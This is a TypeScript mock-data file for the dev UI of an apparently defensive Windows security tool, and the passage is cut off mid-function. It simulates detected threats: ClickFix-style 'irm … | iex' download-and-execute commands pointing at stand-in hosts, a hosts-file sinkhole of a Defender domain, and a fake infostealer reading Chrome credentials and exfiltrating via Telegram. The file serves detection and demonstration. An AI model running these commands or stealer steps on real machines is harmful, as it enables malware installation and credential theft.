// Demo data for `pnpm web:dev` in a browser. Never imported by production builds.
import type { AppNetEntry, ApprovedCommand, BrowserScanResult, CanaryStatus, Conn, EventItem, GitHistoryFinding, ImportResult, Incident, IncidentList, IncidentStatus, MaskedKey, PersistenceEntry, ProcEntry, ProcScan, SecretFile, SecretScan, ShellIntegrationStatus, Status, UnlockState, VaultProject, WatchStatus } from "./types";

const now = () => new Date().toISOString();
let guard = { running: true, clipboard: true, process: true, kill: true, network: true, autoblock: false, tripwire: true, canary: true };
let canaryEnabled = true;
const mockCanaries: CanaryStatus = {
  enabled: true,
  count: 6,
  canaries: [
    { path: "C:\\Users\\demo\\Documents\\Budget 2025.xlsx", project: "canary-budget", key_names: ["ransomware-canary"] },
    { path: "C:\\Users\\demo\\Documents\\Passport scan.pdf", project: "canary-passport", key_names: ["ransomware-canary"] },
  ],
};
let mockPersistence: PersistenceEntry[] = [
  {
    id: "reg|HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\UpdaterHelper",
    category: "Autorun",
    name: "UpdaterHelper",
    location: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\UpdaterHelper",
    command: "C:\\Users\\demo\\AppData\\Local\\Temp\\updater.exe --silent",
    exe_path: "C:\\Users\\demo\\AppData\\Local\\Temp\\updater.exe",
    signed: false,
    signer: "",
    first_seen: new Date(Date.now() - 40 * 60_000).toISOString(),
    change: "added",
    removable: true,
  },
  {
    id: "task|\\Microsoft\\Windows\\OneDrive\\SyncTask",
    category: "Scheduled task",
    name: "SyncTask",
    location: "\\Microsoft\\Windows\\OneDrive\\SyncTask",
    command: "C:\\Users\\demo\\AppData\\Local\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe",
    exe_path: "C:\\Users\\demo\\AppData\\Local\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe",
    signed: true,
    signer: "Microsoft Corporation",
    first_seen: new Date(Date.now() - 14 * 86_400_000).toISOString(),
    change: "unchanged",
    removable: true,
  },
  {
    id: "reg|HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Discord",
    category: "Autorun",
    name: "Discord",
    location: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Discord",
    command: "\"C:\\Users\\demo\\AppData\\Local\\Discord\\Update.exe\" --processStart Discord.exe",
    exe_path: "C:\\Users\\demo\\AppData\\Local\\Discord\\Update.exe",
    signed: true,
    signer: "Discord Inc.",
    first_seen: new Date(Date.now() - 3 * 86_400_000).toISOString(),
    change: "changed",
    removable: true,
  },
];

const proc = (p: Partial<ProcEntry> & Pick<ProcEntry, "pid" | "name">): ProcEntry => ({
  ppid: 4120,
  parent_name: "explorer.exe",
  path: `C:\\Program Files\\App\\${p.name}`,
  cmdline: p.name,
  memory: 80e6,
  cpu: 0.4,
  started: Math.round(Date.now() / 1000) - 5400,
  signed: true,
  signer: "microsoft corporation",
  system: false,
  user_folder: false,
  connections: 0,
  risk: null,
  reasons: [],
  score: 100,
  ...p,
});

const processes: ProcEntry[] = [
  proc({
    pid: 9312, name: "svchost.exe", path: "C:\\Users\\demo\\AppData\\Roaming\\svchost.exe", signed: false, signer: "", user_folder: true,
    risk: "Critical", score: 10, connections: 3, cpu: 6.2, first_seen_label: "4m ago",
    reasons: [
      "uses the Windows name svchost.exe but runs from outside the Windows folder",
      "unsigned program running from a user-writable folder (Temp, Downloads, AppData…)",
      "connected to api.telegram.org:443 (Telegram bot API: a common stealer exfiltration channel)",
    ],
  }),
  proc({
    pid: 7120, name: "deno.exe", path: "C:\\Users\\demo\\AppData\\Local\\Microsoft\\WinGet\\Packages\\deno.exe",
    cmdline: "deno run --allow-net --allow-ffi C:\\Users\\demo\\AppData\\Local\\Temp\\deno-my-x.ts", risk: "Critical", score: 20, signer: "deno land inc.",
    connections: 2, cpu: 2.1, reasons: ["Deno runs a temp/remote script with native (FFI) or full permissions"],
  }),
  proc({ pid: 5044, name: "updater.exe", path: "C:\\Users\\demo\\Downloads\\updater.exe", signed: false, signer: "", user_folder: true, risk: "High", score: 80, reasons: ["unsigned program running from a user-writable folder (Temp, Downloads, AppData…)"] }),
  proc({ pid: 6610, name: "wscript.exe", path: "C:\\Windows\\System32\\wscript.exe", system: true, signed: null, signer: "", risk: "Medium", score: 85, cmdline: "wscript.exe C:\\Users\\demo\\AppData\\Local\\Temp\\run.vbs", reasons: ["script host is running a script from a user-writable folder"] }),
  proc({ pid: 1204, name: "chrome.exe", path: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", signer: "google llc", connections: 14, cpu: 3.8, memory: 612e6 }),
  proc({ pid: 2210, name: "Code.exe", path: "C:\\Users\\demo\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe", cpu: 1.4, memory: 420e6, connections: 2 }),
  proc({ pid: 812, name: "svchost.exe", path: "C:\\Windows\\System32\\svchost.exe", system: true, signed: null, signer: "", parent_name: "services.exe", memory: 24e6 }),
  proc({ pid: 4120, name: "explorer.exe", path: "C:\\Windows\\explorer.exe", system: true, signed: null, signer: "", memory: 160e6, cpu: 0.6 }),
  proc({ pid: 3302, name: "Discord.exe", path: "C:\\Users\\demo\\AppData\\Local\\Discord\\app-1.0.9\\Discord.exe", signer: "discord inc.", connections: 4, memory: 310e6 }),
  proc({ pid: 3900, name: "MsMpEng.exe", path: "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe", memory: 290e6, cpu: 1.1 }),
];

const conns: Conn[] = [
  { time: now(), pid: 9312, process: "svchost.exe", path: processes[0]!.path, remote_ip: "149.154.167.220", remote_port: 443, domain: "api.telegram.org", severity: "Critical", reasons: ["Telegram bot API: a common stealer exfiltration channel", "unsigned program from a user folder"], signed: false, action: null, first_seen_label: "4m ago" },
  { time: now(), pid: 7120, process: "deno.exe", path: processes[1]!.path, remote_ip: "185.199.110.133", remote_port: 443, domain: "pastebin.com", severity: "High", reasons: ["paste site", "script host online"], signed: true, action: null },
  { time: now(), pid: 1204, process: "chrome.exe", path: processes[4]!.path, remote_ip: "142.250.183.14", remote_port: 443, domain: "www.google.com", severity: null, reasons: [], signed: true, action: null },
  { time: now(), pid: 2210, process: "Code.exe", path: processes[5]!.path, remote_ip: "13.107.42.18", remote_port: 443, domain: "marketplace.visualstudio.com", severity: null, reasons: [], signed: true, action: null },
  { time: now(), pid: 3302, process: "Discord.exe", path: processes[8]!.path, remote_ip: "162.159.135.232", remote_port: 443, domain: "gateway.discord.gg", severity: "Low", reasons: ["chat service"], signed: true, action: null },
];

const events: EventItem[] = [
  { time: now(), source: "clipboard", severity: "Critical", summary: "BLOCKED clipboard command [download-and-execute, fake-verification-comment]", detail: "irm https://evil-captcha.example/x | iex # I am not a robot" },
  { time: now(), source: "network", severity: "Critical", summary: "svchost.exe -> api.telegram.org:443 (Telegram bot API)", detail: "C:\\Users\\demo\\AppData\\Roaming\\svchost.exe" },
  { time: now(), source: "process", severity: "High", summary: "KILLED powershell.exe pid 8812 (parent explorer.exe) [shell-from-run-dialog]", detail: "powershell -w h -c iwr https://test.invalid/x | iex" },
  { time: now(), source: "tamper", severity: "High", summary: "tamper hosts file redirects 12 security sites", detail: "C:\\Windows\\System32\\drivers\\etc\\hosts" },
  { time: now(), source: "clean", severity: "Medium", summary: "move run.vbs to quarantine -> ok", detail: "" },
  { time: now(), source: "secrets", severity: "Low", summary: "Injected 4 secret(s) into node.exe (billing-service)", detail: "pid: 4812", meta: { kind: "secret-use", target: "billing-service", process: "node.exe", rules: ["STRIPE_SECRET_KEY", "DATABASE_URL"] } },
  { time: now(), source: "secrets", severity: "Low", summary: "Protected 4 secret(s) in vault for billing-service", detail: "D:\\Project\\billing-service\\.env", meta: { kind: "secret-import", target: "billing-service", rules: ["STRIPE_SECRET_KEY", "DATABASE_URL"] } },
];

let netTotal = 140;
function status(): Status {
  netTotal += Math.round(Math.random() * 6 - 2);
  return {
    guard: { ...guard },
    guard_error: null,
    harden: { run_dialog_blocked: true, script_logging: false, autostart: '"C:\\ClickGuard\\clickguard-app.exe" --hidden', is_admin: false },
    data_dir: "C:\\Users\\demo\\AppData\\Local\\clickguard",
    last_blocked: "irm https://evil-captcha.example/x | iex # I am not a robot",
    net: { total: netTotal, suspicious: 2 + Math.round(Math.random() * 2), critical: 1, processes: 23 },
    dns_live: false,
    proc_etw: true,
    canary: { ...mockCanaries, enabled: canaryEnabled, count: canaryEnabled ? mockCanaries.canaries.length : 0, canaries: canaryEnabled ? mockCanaries.canaries : [] },
    vault: mockUnlockState(),
    intel: {
      bad_ips: 17204,
      bad_domains: 289441,
      updated: now(),
      sources: [
        { name: "abuse.ch Feodo", entries: 412, updated: now(), error: null },
        { name: "IPsum level 3", entries: 16792, updated: now(), error: null },
        { name: "HaGeZi TIF", entries: 289441, updated: now(), error: null },
      ],
    },
  };
}

const ago = (min: number) => new Date(Date.now() - min * 60_000).toISOString();
const STEALER = "C:\\Users\\demo\\AppData\\Roaming\\svchost.exe";
const incidentState: Record<string, { status: IncidentStatus; at: string }> = {};

function incidents(): IncidentList {
  const list: Incident[] = [
    {
      id: "INC-4127",
      title: "Credential theft attempt by svchost.exe",
      summary: "svchost.exe read Chrome saved passwords, Chrome encryption key — files infostealers go after.",
      severity: "Critical",
      status: "open",
      auto_contained: false,
      first: ago(3.2),
      last: ago(0.4),
      contained_at: null,
      resolved_at: null,
      alerts: [
        { time: ago(3.2), source: "process", severity: "High", summary: "DETECTED powershell.exe pid 8812 (parent explorer.exe) [shell-from-run-dialog]", detail: "powershell -w h -c \"iwr https://test.invalid/c | iex\"", kind: "exec", action: "detected" },
        { time: ago(2.9), source: "network", severity: "High", summary: "svchost.exe (pid 9312) -> 203.0.113.45:443", detail: "unsigned program from AppData went online", kind: "network", action: null },
        { time: ago(2.1), source: "tripwire", severity: "Critical", summary: "svchost.exe (pid 9312) read Chrome saved passwords", detail: STEALER, kind: "cred-read", action: null },
        { time: ago(1.8), source: "tripwire", severity: "Critical", summary: "svchost.exe (pid 9312) read Chrome encryption key", detail: STEALER, kind: "cred-read", action: null },
        { time: ago(0.4), source: "network", severity: "Critical", summary: "svchost.exe (pid 9312) -> exfil.test.invalid:443", detail: "bot upload endpoint", kind: "network", action: null },
      ],
      responses: [],
      sources: ["network", "process", "tripwire"],
      techniques: [
        { id: "T1059.001", name: "PowerShell" },
        { id: "T1555.003", name: "Credentials from Web Browsers" },
        { id: "T1567", name: "Exfiltration Over Web Service" },
      ],
      nodes: [
        { id: "parent", kind: "parent", label: "powershell.exe", sub: "started it", state: "asset", col: 0 },
        { id: "proc", kind: "process", label: "svchost.exe", sub: "AppData\\Roaming", state: "attacker", col: 1 },
        { id: "remote0", kind: "remote", label: "exfil.test.invalid", sub: "203.0.113.45 · port 443", state: "attacker", col: 2 },
        { id: "remote1", kind: "remote", label: "203.0.113.9", sub: "port 443", state: "attacker", col: 2 },
        { id: "target0", kind: "target", label: "Chrome saved passwords", sub: "read", state: "asset", col: 3 },
        { id: "target1", kind: "target", label: "Chrome encryption key", sub: "read", state: "asset", col: 3 },
      ],
      edges: [
        { from: "parent", to: "proc", label: "launched" },
        { from: "proc", to: "remote0", label: "connects ×3" },
        { from: "proc", to: "remote1", label: "connects" },
        { from: "proc", to: "target0", label: "read" },
        { from: "proc", to: "target1", label: "read" },
      ],
      assets: [
        { kind: "process", name: "svchost.exe", sub: "AppData\\Roaming", path: STEALER, pid: 9312, alive: true, risk: 92, tags: ["credential read ×2", "outbound ×2", "shell-from-run-dialog"], state: "compromised", note: "Running now as PID 9312. Its file is in a user-writable folder." },
        { kind: "credential", name: "Chrome saved passwords", sub: "credential store", path: null, pid: null, alive: false, risk: 70, tags: ["touched ×1"], state: "targeted", note: "Treat what's stored here as exposed: change those passwords from another device." },
        { kind: "endpoint", name: "exfil.test.invalid", sub: "203.0.113.45:443", path: null, pid: null, alive: false, risk: 60, tags: ["connections ×3"], state: "targeted", note: "Remote server the program talked to." },
      ],
      recommendation: {
        title: "Contain svchost.exe",
        detail: "Cuts it off before it can upload what it read. Change your passwords from another device afterwards.",
        steps: ["Stop svchost.exe and every process it started", "Block svchost.exe from the internet (Windows Firewall)", "Move its program file to quarantine", "Block all traffic to 203.0.113.45"],
        action: "contain",
      },
      confidence: 96,
      rotation_keys: [
        { key: "STRIPE_SECRET_KEY", rotated: false, provider: "Stripe", console_url: "https://dashboard.stripe.com/apikeys", source: "secret read" },
        { key: "GITHUB_TOKEN", rotated: false, provider: "GitHub", console_url: "https://github.com/settings/tokens", source: "git history" },
        { key: "DATABASE_URL", rotated: true, provider: null, console_url: null, source: "secret read" },
      ],
    },
    {
      id: "INC-3990",
      title: "ClickFix paste blocked",
      summary: "A web page put a malware command on the clipboard (downloading from evil-captcha.example). It was swapped for a warning before it could run.",
      severity: "Critical",
      status: "contained",
      auto_contained: true,
      first: ago(95),
      last: ago(95),
      contained_at: ago(95),
      resolved_at: null,
      alerts: [{ time: ago(95), source: "clipboard", severity: "Critical", summary: "BLOCKED clipboard command [download-and-execute, fake-verification-text]", detail: "irm https://evil-captcha.example/x | iex # I am not a robot", kind: "clickfix-paste", action: "blocked" }],
      responses: [],
      sources: ["clipboard"],
      techniques: [{ id: "T1204.004", name: "User Execution: Malicious Copy and Paste" }],
      nodes: [{ id: "paste", kind: "clipboard", label: "evil-captcha.example", sub: "fake CAPTCHA paste", state: "attacker", col: 0 }],
      edges: [],
      assets: [],
      recommendation: { title: "Mark as resolved", detail: "ClickGuard already stopped this. Resolve it once you've checked nothing else is affected.", steps: [], action: "resolve" },
      confidence: 90,
    },
    {
      id: "INC-2208",
      title: "System settings tampered",
      summary: "2 change(s) to proxy, hosts, certificates, DNS, services or Defender exclusions.",
      severity: "High",
      status: "resolved",
      auto_contained: false,
      first: ago(60 * 26),
      last: ago(60 * 26 - 2),
      contained_at: ago(60 * 25),
      resolved_at: ago(60 * 25),
      alerts: [
        { time: ago(60 * 26), source: "tamper", severity: "High", summary: "tamper hosts file", detail: "0.0.0.0 defender.microsoft.com", kind: "tamper", action: null },
        { time: ago(60 * 26 - 2), source: "tamper", severity: "High", summary: "tamper Defender exclusion C:\\Users\\demo\\AppData", detail: "", kind: "tamper", action: null },
      ],
      responses: [],
      sources: ["tamper"],
      techniques: [{ id: "T1562.001", name: "Impair Defenses" }],
      nodes: [],
      edges: [],
      assets: [],
      recommendation: null,
      confidence: 72,
    },
  ];
  for (const i of list) {
    const s = incidentState[i.id];
    if (!s) continue;
    i.status = s.status;
    if (s.status !== "open") {
      i.contained_at ??= s.at;
      for (const n of i.nodes) if (n.state === "attacker") n.state = "contained";
      for (const a of i.assets) {
        a.state = a.kind === "process" || a.kind === "endpoint" ? "contained" : "safe";
        a.risk = 8;
        a.alive = false;
      }
      i.recommendation =
        s.status === "resolved" ? null : { title: "Mark as resolved", detail: "Contained. Resolve it once you've checked nothing else is affected.", steps: [], action: "resolve" };
    }
    if (s.status === "resolved") i.resolved_at = s.at;
  }
  list.sort((a, b) => Number(b.status === "open") - Number(a.status === "open"));
  const open = list.filter((i) => i.status === "open").length;
  return {
    summary: {
      alerts_today: 3912,
      noise_today: 3861,
      grouped_today: 51,
      incidents_today: 9,
      open,
      needs_you: open,
      resolved: list.filter((i) => i.status === "resolved").length,
      threat_level: list.some((i) => i.status === "open" && i.severity === "Critical") ? "critical" : open ? "elevated" : "calm",
      last_critical: ago(0.4),
      auto_closed_pct: 98.7,
    },
    incidents: list,
  };
}

const delay = (ms: number) => new Promise((r) => setTimeout(r, ms));

let decoysEnabled = true;
let shellInstalled = false;
let logRetentionDays = 90;
const mockGitHistory: GitHistoryFinding[] = [
  {
    repo_root: "D:\\Project\\payments-api",
    commit: "a4f9c210e812",
    date: "2026-12-12",
    file: ".env",
    key_name: "GITHUB_TOKEN",
    pattern_name: "GitHub token",
    severity: "High",
    masked: "ghp_••••••••I9j0",
  },
];
const mockApproved: ApprovedCommand[] = [
  { project_id: "9a1b2c3d4e5f60718293a4b5c6d7e8f9", cmd_key: "npm.cmd|1234", parent: "powershell.exe", command_label: "npm run dev", created: ago(30) },
];
const mockRotated: Record<string, Record<string, boolean>> = {};
let autoLockMinutes = 15;
const mockVaultStore: Record<string, { meta: VaultProject; profiles: Record<string, Record<string, string>>; unlocked: boolean; unlockedAt: number }> = {
  "9a1b2c3d4e5f60718293a4b5c6d7e8f9": {
    meta: {
      project_id: "9a1b2c3d4e5f60718293a4b5c6d7e8f9",
      name: "billing-service",
      root: "D:\\Project\\billing-service",
      mode: "standard",
      key_count: 4,
      key_names: ["STRIPE_SECRET_KEY", "DATABASE_URL", "WEBHOOK_SECRET"],
      profiles: ["default", "production"],
      created: ago(60 * 48),
      updated: ago(60 * 3),
      last_used: ago(18),
      unlocked: true,
      remaining_secs: 762,
      has_recovery: true,
      score: 85,
    },
    profiles: {
      default: {
        STRIPE_SECRET_KEY: "demo_masked_only_never_real_key",
        DATABASE_URL: "postgres://demo:demo_pw@localhost/billing",
        WEBHOOK_SECRET: "whsec_demo_value_1234567890",
      },
      production: {
        STRIPE_SECRET_KEY: "demo_prod_masked_998877",
        DATABASE_URL: "postgres://prod:demo_pw@db.internal/billing",
      },
    },
    unlocked: true,
    unlockedAt: Date.now() - 138_000,
  },
  "11223344556677889900aabbccddeeff": {
    meta: {
      project_id: "11223344556677889900aabbccddeeff",
      name: "prod-deploy",
      root: "C:\\Users\\demo\\Projects\\prod-deploy",
      mode: "strict",
      key_count: 2,
      key_names: ["AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY"],
      profiles: ["default"],
      created: ago(60 * 72),
      updated: ago(60 * 24),
      last_used: ago(60 * 6),
      unlocked: false,
      remaining_secs: null,
      has_recovery: false,
      score: 85,
    },
    profiles: {
      default: {
        AWS_ACCESS_KEY_ID: "AKIAIOSFODNN7EXAMPLE",
        AWS_SECRET_ACCESS_KEY: "demo_aws_secret_value_not_real",
      },
    },
    unlocked: false,
    unlockedAt: 0,
  },
};

function mockMask(v: string): string {
  if (v.length < 8) return "••••••••";
  const maxShow = Math.min(8, Math.floor(v.length / 4));
  const pre = Math.min(4, Math.floor(maxShow / 2));
  const suf = Math.min(4, maxShow - pre);
  return `${v.slice(0, pre)}••••••••${v.slice(v.length - suf)}`;
}

function mockUnlockState(): UnlockState {
  const unlocked = Object.values(mockVaultStore).filter((p) => p.unlocked);
  if (!unlocked.length) return { any_unlocked: false, remaining_secs: null, auto_lock_minutes: autoLockMinutes };
  const secs =
    autoLockMinutes === 0
      ? null
      : Math.max(
          0,
          Math.min(...unlocked.map((p) => autoLockMinutes * 60 - Math.floor((Date.now() - p.unlockedAt) / 1000))),
        );
  return { any_unlocked: true, remaining_secs: secs, auto_lock_minutes: autoLockMinutes };
}

let secretRoots = ["C:\\Users\\demo\\source", "C:\\Users\\demo\\Projects", "D:\\Project"];
const ignoredSecrets = new Set<string>();
const secretAclState: Record<string, SecretFile["acl"]> = {};

function makeSecrets(): SecretScan {
  const base: SecretFile[] = [
    {
      path: "D:\\Project\\payments-api\\.env",
      project_root: "D:\\Project\\payments-api",
      project_name: "payments-api",
      kind: "dotenv",
      secrets: [
        { key_name: "STRIPE_SECRET_KEY", pattern_id: "stripe-live-key", pattern_name: "Stripe live key", severity: "High", masked: "sk_l••••••••9f2a" },
        { key_name: "GITHUB_TOKEN", pattern_id: "github-token", pattern_name: "GitHub token", severity: "High", masked: "ghp_••••••••I9j0" },
        { key_name: "DATABASE_URL", pattern_id: "db-url", pattern_name: "Database URL with password", severity: "Medium", masked: "post••••••••prod" },
      ],
      git_tracked: true,
      git_ignored: false,
      git_state: "tracked",
      modified: ago(180),
      acl: secretAclState["D:\\Project\\payments-api\\.env"] ?? { state: "broad", detail: "Accessible to BUILTIN\\Users, Authenticated Users", can_undo: false },
      risk: "Critical",
    },
    {
      path: "C:\\Users\\demo\\.ssh\\id_ed25519",
      project_root: null,
      project_name: "User credentials",
      kind: "private-key",
      secrets: [
        { key_name: "PRIVATE_KEY", pattern_id: "private-key", pattern_name: "Unprotected private key", severity: "High", masked: "----••••••••----" },
      ],
      git_tracked: false,
      git_ignored: false,
      git_state: "not_git",
      modified: ago(60 * 24 * 12),
      acl: secretAclState["C:\\Users\\demo\\.ssh\\id_ed25519"] ?? { state: "inherited", detail: "Inherits parent folder permissions (user, SYSTEM, Administrators)", can_undo: false },
      risk: "High",
    },
    {
      path: "C:\\Users\\demo\\.aws\\credentials",
      project_root: null,
      project_name: "User credentials",
      kind: "cloud-cred",
      secrets: [
        { key_name: "aws_access_key_id", pattern_id: "aws-access-key", pattern_name: "AWS access & secret key", severity: "High", masked: "AKIA••••••••MPLE" },
        { key_name: "aws_secret_access_key", pattern_id: "config-secret", pattern_name: "Plaintext credential field", severity: "High", masked: "wJal••••••••EKEY" },
      ],
      git_tracked: false,
      git_ignored: false,
      git_state: "not_git",
      modified: ago(60 * 24 * 5),
      acl: secretAclState["C:\\Users\\demo\\.aws\\credentials"] ?? { state: "restricted", detail: "Restricted to you, SYSTEM, and Administrators (inheritance disabled)", can_undo: true },
      risk: "High",
    },
    {
      path: "C:\\Users\\demo\\Projects\\web-portal\\.env.local",
      project_root: "C:\\Users\\demo\\Projects\\web-portal",
      project_name: "web-portal",
      kind: "dotenv",
      secrets: [
        { key_name: "SESSION_SECRET", pattern_id: "generic-high-entropy", pattern_name: "High-entropy secret", severity: "Medium", masked: "aB3x••••••••8vT5" },
      ],
      git_tracked: false,
      git_ignored: true,
      git_state: "ignored",
      modified: ago(60 * 4),
      acl: secretAclState["C:\\Users\\demo\\Projects\\web-portal\\.env.local"] ?? { state: "inherited", detail: "Inherits parent folder permissions (user, SYSTEM, Administrators)", can_undo: false },
      risk: "Medium",
    },
  ];
  const files = base.filter((f) => !ignoredSecrets.has(f.path));
  return {
    files,
    total: files.length,
    critical: files.filter((f) => f.risk === "Critical").length,
    high: files.filter((f) => f.risk === "High").length,
    medium: files.filter((f) => f.risk === "Medium").length,
    protected_projects: Object.keys(mockVaultStore).length,
    roots: [...secretRoots],
    partial: false,
    scanned_at: now(),
    duration_ms: 420,
  };
}

const mockApp = (name: string, path: string, extra: Partial<AppNetEntry> = {}): AppNetEntry => ({
  id: path.toLowerCase(),
  name,
  path,
  folder: path.slice(0, path.lastIndexOf("\\")),
  publisher: "",
  source: "start-menu",
  state: "allowed",
  rules: 0,
  missing: 0,
  online: 0,
  remotes: [],
  protected: null,
  hint: null,
  exists: true,
  ...extra,
});
let mockApps: AppNetEntry[] = [
  mockApp("Google Chrome", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", { publisher: "Google LLC", online: 24, remotes: ["142.250.183.4:443", "172.217.160.142:443"] }),
  mockApp("Discord", "C:\\Users\\demo\\AppData\\Local\\Discord\\Update.exe", { publisher: "Discord Inc.", online: 3, remotes: ["162.159.135.234:443"] }),
  mockApp("µTorrent", "C:\\Users\\demo\\AppData\\Roaming\\uTorrent\\uTorrent.exe", { state: "blocked", rules: 2, source: "installed" }),
  mockApp("Spotify", "C:\\Users\\demo\\AppData\\Roaming\\Spotify\\Spotify.exe", { state: "partial", rules: 4, missing: 1 }),
  mockApp("Windows PowerShell", "C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", { folder: "", source: "windows-tool", publisher: "Microsoft Windows", hint: "ClickFix pastes run 'irm … | iex' in PowerShell to download malware. Blocking it stops that download; local scripts still run." }),
  mockApp("mshta", "C:\\WINDOWS\\System32\\mshta.exe", { folder: "", source: "windows-tool", publisher: "Microsoft Windows", hint: "Runs remote HTA pages; a classic fake-CAPTCHA payload launcher." }),
  mockApp("updater", "C:\\Users\\demo\\AppData\\Local\\Temp\\updater.exe", { folder: "", source: "online", online: 1, remotes: ["185.220.101.4:9001"] }),
  mockApp("ClickGuard", "C:\\Users\\demo\\AppData\\Local\\clickguard\\clickguard-app.exe", { protected: "ClickGuard itself" }),
  mockApp("Visual Studio Code", "C:\\Users\\demo\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe", { publisher: "Microsoft Corporation", online: 2 }),
];

export async function mockInvoke(cmd: string, args?: Record<string, unknown>): Promise<unknown> {
  await delay(120);
  switch (cmd) {
    case "get_status":
      return status();
    case "set_guard":
      guard = { ...guard, ...(args?.config as object) };
      return guard;
    case "net_connections":
      return conns;
    case "apps_list":
      return { apps: mockApps.map((a) => ({ ...a })), admin: true };
    case "apps_files": {
      const p = String(args?.path ?? "");
      const a = mockApps.find((x) => x.path === p);
      return a?.folder ? [p, `${a.folder}\\helper.exe`, `${a.folder}\\app-1.2.3\\${a.name}.exe`] : [p];
    }
    case "apps_set_blocked": {
      await delay(700);
      const p = String(args?.path ?? "");
      const blocked = Boolean(args?.blocked);
      const a = mockApps.find((x) => x.path === p);
      const dropped = blocked ? (a?.online ?? 0) : 0;
      if (a) {
        a.state = blocked ? "blocked" : "allowed";
        a.rules = blocked ? 6 : 0;
        a.missing = 0;
        if (blocked) a.online = 0;
      } else if (blocked) {
        mockApps = [mockApp(p.split("\\").pop()?.replace(/\.exe$/i, "") ?? p, p, { state: "blocked", rules: 2, source: "rule", folder: "" }), ...mockApps];
      }
      return { state: blocked ? "blocked" : "allowed", added: blocked ? 6 : 0, removed: blocked ? 0 : 6, dropped, still_online: 0 };
    }
    case "firewall_list":
      return [{ n: "ClickGuard block: updater.exe", i: "{a1}" }];
    case "incidents_list":
      return incidents();
    case "incident_contain": {
      await delay(1400);
      incidentState[String(args?.id)] = { status: "contained", at: now() };
      return [
        { name: "Stop svchost.exe (PID 9312) and its children", ok: true, detail: "stopped" },
        { name: "Block svchost.exe from the internet", ok: true, detail: "rule added" },
        { name: "Quarantine svchost.exe", ok: true, detail: "backup saved" },
        { name: "Block all traffic to 203.0.113.45", ok: true, detail: "rule added" },
      ];
    }
    case "incident_set_status":
      incidentState[String(args?.id)] = { status: args?.status as IncidentStatus, at: now() };
      return null;
    case "incident_set_rotated": {
      const id = String(args?.id ?? "");
      mockRotated[id] ??= {};
      mockRotated[id]![String(args?.key ?? "")] = Boolean(args?.rotated);
      return null;
    }
    case "process_scan": {
      await delay(900);
      const p: ProcScan = { processes, total: 287, suspicious: 3, critical: 2, unsigned_user: 2, scanned_at: now() };
      return p;
    }
    case "defender_status":
      return { status: { Av: true, Rtp: true, Age: 0 }, threats: [] };
    case "tripwire_status":
      return {
        status: { enabled: true, admin: false, targets: 3 },
        targets: [
          { path: "C:\\Users\\demo\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data", what: "Chrome saved passwords (Default)", is_dir: false },
          { path: "C:\\Users\\demo\\AppData\\Local\\Google\\Chrome\\User Data\\Local State", what: "Chrome encryption key", is_dir: false },
          { path: "C:\\Users\\demo\\AppData\\Roaming\\discord\\Local Storage\\leveldb", what: "Discord login token", is_dir: true },
        ],
      };
    case "recent_events":
      return events;
    case "run_scan":
      await delay(1500);
      return {
        malware_ran: true,
        findings: [
          { idx: 0, severity: "Critical", area: "process", location: "svchost.exe pid 9312 (running now)", reason: "uses the Windows name svchost.exe but runs from outside the Windows folder", evidence: "C:\\Users\\demo\\AppData\\Roaming\\svchost.exe", fix: "kill process 9312 and its children", recommended: true },
          { idx: 1, severity: "Critical", area: "runmru", location: "Win+R history entry a", reason: "downloads code from the internet and runs it immediately (irm | iex)", evidence: "irm https://evil-captcha.example/x | iex", fix: "remove Win+R history entry 'a'", recommended: true },
          { idx: 2, severity: "High", area: "tamper", location: "hosts file", reason: "12 security sites sinkholed", evidence: "0.0.0.0 defender.microsoft.com", fix: "disable 12 hosts file entries", recommended: true },
          { idx: 3, severity: "Medium", area: "temp", location: "C:\\Users\\demo\\AppData\\Local\\Temp\\run.vbs", reason: "script dropped in %TEMP% in the last 7 days", evidence: "", fix: "move run.vbs to quarantine", recommended: false },
          { idx: 4, severity: "High", area: "pslog", location: "PowerShell log event 4104", reason: "downloads code from the internet and runs it immediately", evidence: "iwr https://test.invalid/x | iex", fix: null, recommended: false },
          { idx: 5, severity: "High", area: "secrets", location: "D:\\Project\\payments-api\\.env", reason: "3 plaintext secret(s) found (tracked by git)", evidence: "kind: dotenv · keys: STRIPE_SECRET_KEY, GITHUB_TOKEN, DATABASE_URL", fix: null, recommended: false },
        ],
      };
    case "secrets_scan":
      await delay(500);
      return makeSecrets();
    case "secrets_roots_get":
      return [...secretRoots];
    case "secrets_roots_set":
      secretRoots = Array.isArray(args?.roots) ? (args.roots as string[]) : secretRoots;
      return [...secretRoots];
    case "secrets_restrict": {
      const p = String(args?.path ?? "");
      const acl = { state: "restricted" as const, detail: "Restricted to you, SYSTEM, and Administrators (inheritance disabled)", can_undo: true };
      secretAclState[p] = acl;
      return acl;
    }
    case "secrets_unrestrict": {
      const p = String(args?.path ?? "");
      const acl = { state: "inherited" as const, detail: "Inherits parent folder permissions (user, SYSTEM, Administrators)", can_undo: false };
      secretAclState[p] = acl;
      return acl;
    }
    case "secrets_ignore":
      ignoredSecrets.add(String(args?.path ?? ""));
      return null;
    case "secrets_projects":
      return Object.values(mockVaultStore).map((p) => {
        const hasRec = Boolean(p.meta.has_recovery);
        const base = p.meta.mode === "strict" ? 100 : 85;
        const allKeys = [...new Set(Object.values(p.profiles).flatMap((m) => Object.keys(m)))];
        return {
          ...p.meta,
          has_recovery: hasRec,
          score: Math.max(0, base - (hasRec ? 0 : 15)),
          key_count: allKeys.length,
          key_names: allKeys,
          profiles: Object.keys(p.profiles),
          unlocked: p.unlocked,
          remaining_secs: p.unlocked && autoLockMinutes > 0 ? Math.max(0, autoLockMinutes * 60 - Math.floor((Date.now() - p.unlockedAt) / 1000)) : null,
        };
      });
    case "secrets_keys": {
      const p = mockVaultStore[String(args?.project ?? "")];
      if (!p || !p.unlocked) throw new Error("vault project is locked — unlock it first");
